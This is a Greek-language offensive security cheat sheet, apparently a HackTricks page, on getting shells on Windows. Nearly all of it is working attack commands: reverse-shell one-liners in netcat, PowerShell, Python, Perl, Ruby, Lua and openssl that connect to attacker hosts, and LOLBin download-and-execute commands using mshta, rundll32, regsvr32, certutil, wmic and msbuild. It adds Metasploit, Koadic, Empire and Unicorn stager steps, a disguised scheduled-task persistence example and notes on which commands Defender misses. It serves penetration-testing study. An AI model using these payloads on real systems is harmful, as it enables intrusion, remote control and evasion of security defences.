# <span class="translation-source-anchor" id="shells---windows"></span>Κέλυφη - Windows

{{#include ../../banners/hacktricks-training.md}}

## Lolbas

Η σελίδα [lolbas-project.github.io](https://lolbas-project.github.io/) αφορά τα Windows, όπως ακριβώς η [https://gtfobins.github.io/](https://gtfobins.github.io/) αφορά το Linux.<sup>[[13]](#references)[[14]](#references)</sup>
Τα Windows χρησιμοποιούν διακριτικά πρόσβασης και προνόμια για την ασφάλεια διεργασιών, ενώ τα Windows 11 περιλαμβάνουν επίσης μια προαιρετική εντολή `sudo`.<sup>[[11]](#references)[[12]](#references)</sup> Είναι χρήσιμο να γνωρίζετε **πώς** μπορούν να χρησιμοποιηθούν (κακόβουλα) ορισμένα **δυαδικά αρχεία** για την εκτέλεση απροσδόκητων ενεργειών, όπως η **εκτέλεση αυθαίρετου κώδικα**.<sup>[[13]](#references)</sup>

Τα βασικά payloads αντίστροφου κελύφους για Windows που συγκεντρώνονται παρακάτω τεκμηριώνονται επίσης στα cheat sheets των HighOn.Coffee και PayloadsAllTheThings· προσαρμόστε τις διαδρομές και τους εγκατεστημένους διερμηνευτές για τον στόχο.<sup>[[1]](#references)[[4]](#references)</sup>

## NC

```bash
nc.exe -e cmd.exe <Attacker_IP> <PORT>
```

## NCAT

θύμα

```
ncat.exe <Attacker_IP> <PORT>  -e "cmd.exe /c (cmd.exe  2>&1)"
#Encryption to bypass firewall
ncat.exe <Attacker_IP> <PORT eg.443> --ssl -e "cmd.exe /c (cmd.exe  2>&1)"
```

επιτιθέμενος

```
ncat -l <PORT>
#Encryption to bypass firewall
ncat -l <PORT eg.443> --ssl
```

## SBD

**Το [sbd](https://www.kali.org/tools/sbd/) είναι μια φορητή και ασφαλής εναλλακτική του Netcat**. Λειτουργεί σε συστήματα τύπου Unix και Win32. Με δυνατότητες όπως ισχυρή κρυπτογράφηση, εκτέλεση προγραμμάτων, προσαρμόσιμες θύρες προέλευσης και συνεχή επανασύνδεση, το sbd προσφέρει μια ευέλικτη λύση για επικοινωνία TCP/IP. Οι χρήστες Windows μπορούν να χρησιμοποιήσουν την έκδοση sbd.exe από τη διανομή Kali Linux ως αξιόπιστη αντικατάσταση του Netcat.<sup>[[15]](#references)</sup>

```bash
# Victims machine
sbd -l -p 4444 -e bash -v -n
listening on port 4444


# Atackers
sbd 10.10.10.10 4444
id
uid=0(root) gid=0(root) groups=0(root)
```

## Python

```bash
#Windows
C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)), [[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(), __ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: __exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in [((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda __after: __after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for __g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in [(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in [(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in [(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: (__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']), __after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in [(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket', __g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading'] in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))), globals(), __import__('contextlib'))"
```

## Perl

```bash
perl -e 'use Socket;$i="ATTACKING-IP";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKING-IP:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
#Windows
ruby -rsocket -e 'c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## Lua

```bash
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## OpenSSH

Επιτιθέμενος (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port> #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port2> #Here yo will be able to get the response
```

Θύμα

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## Powershell

```bash
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://10.2.0.5/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.9:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://10.222.0.26:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.13:8000/PowerUp.ps1') | powershell -noprofile
```

Διεργασία που πραγματοποιεί δικτυακή κλήση: **powershell.exe**\
Payload εγγράφηκε στον δίσκο: **ΟΧΙ** (_τουλάχιστον πουθενά δεν μπόρεσα να εντοπίσω χρησιμοποιώντας το procmon !_).<sup>[[5]](#references)</sup>

```bash
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

Διεργασία που πραγματοποιεί κλήση δικτύου: **svchost.exe**\
Φορτίο που εγγράφεται στον δίσκο: **τοπική cache του client WebDAV**.<sup>[[5]](#references)</sup>

**Μονογραμμική εντολή:**

```bash
$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

**Βρείτε περισσότερες πληροφορίες για διαφορετικά κελύφη Powershell στο τέλος αυτού του εγγράφου**

## Mshta

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

```bash
mshta http://webserver/payload.hta
```

```bash
mshta \\webdavserver\folder\payload.hta
```

#### <span class="translation-source-anchor" id="example-of-hta-psh-reverse-shell-use-hta-to-download-and-execute-ps-backdoor"></span>**Παράδειγμα αντίστροφου κελύφους hta-psh (χρήση hta για λήψη και εκτέλεση οπίσθιας πόρτας PS)**

```xml
 <scRipt language="VBscRipT">CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://119.91.129.12:8080/1.ps1')"</scRipt>
```

**Μπορείτε πολύ εύκολα να κατεβάσετε και να εκτελέσετε ένα Koadic zombie χρησιμοποιώντας τον stager hta**.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="hta-example"></span>Παράδειγμα hta

[**Από εδώ**](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f).<sup>[[7]](#references)</sup>

```xml
<html>
<head>
<HTA:APPLICATION ID="HelloExample">
<script language="jscript">
        var c = "cmd.exe /c calc.exe";
        new ActiveXObject('WScript.Shell').Run(c);
</script>
</head>
<body>
<script>self.close();</script>
</body>
</html>
```

#### **mshta - sct**

[**Από εδώ**](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17).<sup>[[8]](#references)</sup>

```xml
<?XML version="1.0"?>
<!-- rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";o=GetObject("script:http://webserver/scriplet.sct");window.close();  -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:http://webserver/scriplet.sct"")")) -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:C:\local\path\scriptlet.sct"")")) -->
<scriptlet>
<public>
</public>
<script language="JScript">
<![CDATA[
    var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
]]>
</script>
</scriptlet>
```

#### **Mshta - Metasploit**

```bash
use exploit/windows/misc/hta_server
msf exploit(windows/misc/hta_server) > set srvhost 192.168.1.109
msf exploit(windows/misc/hta_server) > set lhost 192.168.1.109
msf exploit(windows/misc/hta_server) > exploit
```

```bash
Victim> mshta.exe //192.168.1.109:8080/5EEiDSd70ET0k.hta #The file name is given in the output of metasploit
```

**Εντοπίστηκε από το Defender**

## **Rundll32**

[**Παράδειγμα DLL hello world**](https://github.com/carterjones/hello-world-dll)

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
rundll32 \\webdavserver\folder\payload.dll,entrypoint
```

```bash
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";o=GetObject("script:http://webserver/payload.sct");window.close();
```

**Εντοπίζεται από το Defender**

**Rundll32 - sct**

Χρησιμοποιήστε ξανά το scriptlet που εμφανίζεται στην ενότητα [mshta - sct](#mshta-sct)· το αρχικό σχόλιό του περιέχει τον αντίστοιχο launcher `rundll32.exe`.<sup>[[8]](#references)</sup>

#### **Rundll32 - Metasploit**

```bash
use windows/smb/smb_delivery
run
#You will be given the command to run in the victim: rundll32.exe \\10.2.0.5\Iwvc\test.dll,0
```

**Rundll32 - Koadic**

```bash
use stager/js/rundll32_js
set SRVHOST 192.168.1.107
set ENDPOINT sales
run
#Koadic will tell you what you need to execute inside the victim, it will be something like:
rundll32.exe javascript:"\..\mshtml, RunHTMLApplication ";x=new%20ActiveXObject("Msxml2.ServerXMLHTTP.6.0");x.open("GET","http://10.2.0.5:9997/ownmG",false);x.send();eval(x.responseText);window.close();
```

## Regsvr32

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
regsvr32 /u /n /s /i:http://webserver/payload.sct scrobj.dll
```

```
regsvr32 /u /n /s /i:\\webdavserver\folder\payload.sct scrobj.dll
```

**Εντοπίστηκε από τον αμυνόμενο**

#### <span class="translation-source-anchor" id="regsvr32--arbitrary-dll-export-with-i-argument-gatekeeping--persistence"></span>Regsvr32 – αυθαίρετη εξαγωγή DLL με όρισμα /i (έλεγχος εκτέλεσης & persistence)

Εκτός από τη φόρτωση απομακρυσμένων scriptlet (`scrobj.dll`), το `regsvr32.exe` φορτώνει ένα τοπικό DLL και καλεί τις εξαγωγές `DllRegisterServer`/`DllUnregisterServer`. Οι προσαρμοσμένοι φορτωτές συχνά κάνουν κατάχρηση αυτού του μηχανισμού για να εκτελέσουν αυθαίρετο κώδικα, ενώ παράλληλα περνούν απαρατήρητοι ως υπογεγραμμένο LOLBin. Δύο τακτικές που έχουν παρατηρηθεί στην πράξη:<sup>[[6]](#references)</sup>

- Όρισμα ελέγχου εκτέλεσης: το DLL τερματίζεται αν δεν δοθεί ένας συγκεκριμένος διακόπτης μέσω του `/i:<arg>`, π.χ. `/i:--type=renderer` ώστε να μιμείται διεργασίες-θυγατρικές renderer του Chromium. Αυτό περιορίζει την τυχαία εκτέλεση και δυσκολεύει τα sandbox.
- Persistence: προγραμματίστε την εκτέλεση του DLL από το `regsvr32` με αθόρυβη λειτουργία, υψηλά προνόμια και το απαιτούμενο όρισμα `/i`, μεταμφιέζοντάς την σε εργασία ενημέρωσης:
  ```powershell
  Register-ScheduledTask \
    -Action (New-ScheduledTaskAction -Execute "regsvr32" -Argument "/s /i:--type=renderer \"%APPDATA%\Microsoft\SystemCertificates\<name>.dll\"") \
    -Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)) \
    -TaskName 'GoogleUpdaterTaskSystem196.6.2928.90.{FD10B0DF-...}' \
    -TaskPath '\\GoogleSystem\\GoogleUpdater' \
    -Settings (New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit 0 -DontStopOnIdleEnd) \
    -RunLevel Highest
  ```

Δείτε επίσης: παραλλαγή του ClickFix που μεταφέρει περιεχόμενο από το πρόχειρο στο PowerShell, το οποίο προετοιμάζει ένα JS loader και αργότερα εξασφαλίζει επιμονή με το `regsvr32`.<sup>[[6]](#references)</sup>
{{#ref}}
../../generic-methodologies-and-resources/phishing-methodology/clipboard-hijacking.md
{{#endref}}


[**Από εδώ**](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1).<sup>[[9]](#references)</sup>

```html
<?XML version="1.0"?>
<!-- regsvr32 /u /n /s /i:http://webserver/regsvr32.sct scrobj.dll -->
<!-- regsvr32 /u /n /s /i:\\webdavserver\folder\regsvr32.sct scrobj.dll -->
<scriptlet>
<registration
    progid="PoC"
    classid="{10001111-0000-0000-0000-0000FEEDACDC}" >
    <script language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
        ]]>
</script>
</registration>
</scriptlet>
```

#### **Regsvr32 - Metasploit**

```bash
use multi/script/web_delivery
set target 3
set payload windows/meterpreter/reverse/tcp
set lhost 10.2.0.5
run
#You will be given the command to run in the victim: regsvr32 /s /n /u /i:http://10.2.0.5:8080/82j8mC8JBblt.sct scrobj.dll
```

**Μπορείτε να κατεβάσετε και να εκτελέσετε πολύ εύκολα ένα Koadic zombie χρησιμοποιώντας το stager regsvr**.<sup>[[3]](#references)</sup>

## Certutil

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

Κατεβάστε ένα B64dll, αποκωδικοποιήστε το και εκτελέστε το.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.dll & C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil /logfile= /LogToConsole=false /u payload.dll
```

Κατεβάστε ένα B64exe, αποκωδικοποιήστε το και εκτελέστε το.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.exe & payload.exe
```

**Εντοπίστηκε από το Defender**

## **Cscript/Wscript**

```bash
powershell.exe -c "(New-Object System.NET.WebClient).DownloadFile('http://10.2.0.5:8000/reverse_shell.vbs',\"$env:temp\test.vbs\");Start-Process %windir%\system32\cscript.exe \"$env:temp\test.vbs\""
```

**Cscript - Metasploit**

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 -f vbs > shell.vbs
```

**Εντοπίστηκε από το Defender**

## PS-Bat

```bash
\\webdavserver\folder\batchfile.bat
```

Διεργασία που πραγματοποιεί την κλήση δικτύου: **svchost.exe**\
Payload που εγγράφεται στον δίσκο: **Τοπική προσωρινή μνήμη του client WebDAV**.<sup>[[5]](#references)</sup>

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 > shell.bat
impacket-smbserver -smb2support kali `pwd`
```

```bash
\\10.8.0.3\kali\shell.bat
```

**Εντοπίστηκε από το Defender**

## **MSIExec**

Επιτιθέμενος

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.2.0.5 lport=1234 -f msi > shell.msi
python -m SimpleHTTPServer 80
```

Θύμα:

```
victim> msiexec /quiet /i \\10.2.0.5\kali\shell.msi
```

**Εντοπίστηκε**

## **Wmic**

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
wmic os get /format:"https://webserver/payload.xsl"
```

Παράδειγμα αρχείου xsl [από εδώ](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7).<sup>[[10]](#references)</sup>

```xml
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt" xmlns:user="placeholder" version="1.0">
<output method="text"/>
    <ms:script implements-prefix="user" language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("cmd.exe /c echo IEX(New-Object Net.WebClient).DownloadString('http://10.2.0.5/shell.ps1') | powershell -noprofile -");
        ]]>
    </ms:script>
</stylesheet>
```

**Δεν εντοπίστηκε**

**Μπορείτε να κατεβάσετε και να εκτελέσετε πολύ εύκολα ένα Koadic zombie χρησιμοποιώντας τον stager wmic**.<sup>[[3]](#references)</sup>

## Msbuild

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```
cmd /V /c "set MB="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" & !MB! /noautoresponse /preprocess \\webdavserver\folder\payload.xml > payload.xml & !MB! payload.xml"
```

Αυτό το έργο τεκμηριώνει το MSBuildShell ως κεντρικό υπολογιστή PowerShell που μπορεί να παρακάμψει τη λευκή λίστα εφαρμογών και τους περιορισμούς του `powershell.exe` και να παρέχει ένα κέλυφος παρόμοιο με το PowerShell.<sup>[[16]](#references)</sup>\
Απλώς κατεβάστε το και εκτελέστε το: [https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj](https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj).<sup>[[16]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe MSBuildShell.csproj
```

**Δεν εντοπίστηκε**

Ένα κακόβουλο έργο C# μπορεί επίσης να εκτελέσει έναν [στόχο MSBuild κατά τον σχεδιασμό όταν ανοίγεται στο Visual Studio](../../desktop-application-security/visual-studio-project-msbuild-execution.md), πριν κάποιος επικαλεστεί ρητά το `MSBuild.exe` ή κάνει build του έργου.<sup>[[28]](#references)</sup>

## **CSC**

Μεταγλώττιση κώδικα C# στον υπολογιστή του θύματος.<sup>[[17]](#references)[[18]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /unsafe /out:shell.exe shell.cs
```

Μπορείτε να κατεβάσετε ένα βασικό reverse shell σε C# από εδώ: [https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc](https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc)

**Δεν εντοπίστηκε**

## **Regasm/Regsvc**

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /u \\webdavserver\folder\payload.dll
```

**Δεν το έχω δοκιμάσει**

[**https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182**](https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182).<sup>[[2]](#references)</sup>

## Odbcconf

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
odbcconf /s /a {regsvr \\webdavserver\folder\payload_dll.txt}
```

**Δεν το έχω δοκιμάσει**

[**https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2**](https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="powershell-shells"></span>Κέλυφη Powershell

### PS-Nishang

[https://github.com/samratashok/nishang](https://github.com/samratashok/nishang)

Στον φάκελο **Shells** υπάρχουν πολλά διαφορετικά κελύφη. Για να κατεβάσετε και να εκτελέσετε το Invoke-_PowerShellTcp.ps1_, δημιουργήστε ένα αντίγραφο του script και προσθέστε στο τέλος του αρχείου:<sup>[[19]](#references)</sup>

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.2.0.5 -Port 4444
```

Ξεκινήστε να διαθέτετε το script μέσω ενός web server και εκτελέστε το στην πλευρά του θύματος:<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.11.0.134/shell2.ps1')|iex"
```

Το Defender δεν το ανιχνεύει ως κακόβουλο κώδικα (ακόμα, 3/04/2019).

**TODO: Έλεγχος άλλων shells του nishang**

### **PS-Powercat**

[**https://github.com/besimorhino/powercat**](https://github.com/besimorhino/powercat)

Κατεβάστε το, εκκινήστε έναν web server, εκκινήστε τον listener και εκτελέστε το στην πλευρά του θύματος:<sup>[[22]](#references)</sup>

```
 powershell -exec bypass -c "iwr('http://10.2.0.5/powercat.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

Το Defender δεν το ανιχνεύει ως κακόβουλο κώδικα (ακόμα, 3/04/2019).

**Άλλες επιλογές που προσφέρει το powercat:**

Bind shells, Reverse shell (TCP, UDP, DNS), ανακατεύθυνση θύρας, μεταφόρτωση/λήψη, δημιουργία payloads, φιλοξενία αρχείων...<sup>[[22]](#references)</sup>

```
Serve a cmd Shell:
    powercat -l -p 443 -e cmd
Send a cmd Shell:
    powercat -c 10.1.1.1 -p 443 -e cmd
Send a powershell:
    powercat -c 10.1.1.1 -p 443 -ep
Send a powershell UDP:
    powercat -c 10.1.1.1 -p 443 -ep -u
TCP Listener to TCP Client Relay:
    powercat -l -p 8000 -r tcp:10.1.1.16:443
Generate a reverse tcp payload which connects back to 10.1.1.15 port 443:
    powercat -c 10.1.1.15 -p 443 -e cmd -g
Start A Persistent Server That Serves a File:
    powercat -l -p 443 -i C:\inputfile -rep
```

### Empire

[https://github.com/EmpireProject/Empire](https://github.com/EmpireProject/Empire)

Δημιουργήστε έναν εκκινητή PowerShell, αποθηκεύστε τον σε αρχείο και κατεβάστε τον και εκτελέστε τον.<sup>[[23]](#references)[[26]](#references)[[27]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/launcher.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

**Εντοπίστηκε ως κακόβουλος κώδικας**

### MSF-Unicorn

[https://github.com/trustedsec/unicorn](https://github.com/trustedsec/unicorn)

Δημιουργήστε μια έκδοση PowerShell του backdoor του Metasploit χρησιμοποιώντας το unicorn.<sup>[[24]](#references)</sup>

```
python unicorn.py windows/meterpreter/reverse_https 10.2.0.5 443
```

Εκκινήστε το msfconsole με τον πόρο που δημιουργήθηκε:<sup>[[24]](#references)</sup>

```
msfconsole -r unicorn.rc
```

Εκκινήστε έναν web server που φιλοξενεί το αρχείο _powershell_attack.txt_ και εκτελέστε στο θύμα:<sup>[[24]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/powershell_attack.txt')|iex"
```

**Εντοπίστηκε ως κακόβουλος κώδικας**

## <span class="translation-source-anchor" id="more"></span>Περισσότερα

[PS>Attack](https://github.com/jaredhaight/PSAttack) Κονσόλα PS με προφορτωμένες ορισμένες επιθετικές μονάδες PS (κρυπτογραφημένες)\
[https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f9](https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f93c)[\
[WinPWN](https://github.com/SecureThisShit/WinPwn) Κονσόλα PS με ορισμένες επιθετικές μονάδες PS και ανίχνευση proxy (IEX).<sup>[[25]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Συνοπτικός οδηγός Reverse Shell: PHP, ASP, Netcat, Bash και Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Τα GitHub Gists του Arno0x](https://gist.github.com/Arno0x)
- [3] [Koadic – Πλαίσιο Command & Control COM](https://www.hackingarticles.in/koadic-com-command-control-framework/)
- [4] [Συνοπτικός οδηγός Reverse Shell - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [Μονογραμμικές εντολές Windows για λήψη απομακρυσμένου payload και εκτέλεση αυθαίρετου κώδικα](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)
- [6] [Έρευνα Check Point – Κάτω από την αγνή κουρτίνα: Από RAT σε Builder και σε Coder](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [7] [calc.hta – Παράδειγμα αντίστροφης εκτέλεσης HTA (gist του Arno0x)](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f)
- [8] [scriptlet.sct – Παράδειγμα scriptlet mshta/rundll32 (gist του Arno0x)](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17)
- [9] [regsvr32.sct – Παράδειγμα scriptlet Regsvr32 (gist του Arno0x)](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1)
- [10] [wmic.xsl – Παράδειγμα φύλλου στυλ XSL WMIC (gist του Arno0x)](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7)
- [11] [Διακριτικά πρόσβασης – Εφαρμογές Win32 (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens)
- [12] [Sudo για Windows (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/advanced-settings/sudo/)
- [13] [LOLBAS](https://lolbas-project.github.io/)
- [14] [GTFOBins](https://gtfobins.github.io/)
- [15] [sbd | Εργαλεία Kali Linux](https://www.kali.org/tools/sbd/)
- [16] [MSBuildShell](https://github.com/Cn33liz/MSBuildShell)
- [17] [Επιλογές μεταγλωττιστή – κανόνες δυνατοτήτων γλώσσας (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/language)
- [18] [Επιλογές μεταγλωττιστή – επιλογές εξόδου (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/output)
- [19] [Nishang](https://github.com/samratashok/nishang)
- [20] [Invoke-WebRequest (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/Microsoft.PowerShell.Utility/Invoke-WebRequest?view=powershell-5.1)
- [21] [Invoke-Expression (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression?view=powershell-7.5)
- [22] [powercat](https://github.com/besimorhino/powercat)
- [23] [Empire (αρχειοθετημένο αποθετήριο)](https://github.com/EmpireProject/Empire)
- [24] [Unicorn](https://github.com/trustedsec/unicorn)
- [25] [WinPwn](https://github.com/SecureThisShit/WinPwn)
- [26] [Wiki του Empire](https://bc-security.gitbook.io/empire-wiki/)
- [27] [multi_generate_agent | Wiki του Empire](https://bc-security.gitbook.io/empire-wiki/stagers/multi_generate_agent)
- [28] [Unit 42 - Η εκστρατεία Blinder Tunnel στοχεύει κρίσιμες υποδομές του Ιράκ](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../../banners/hacktricks-training.md}}
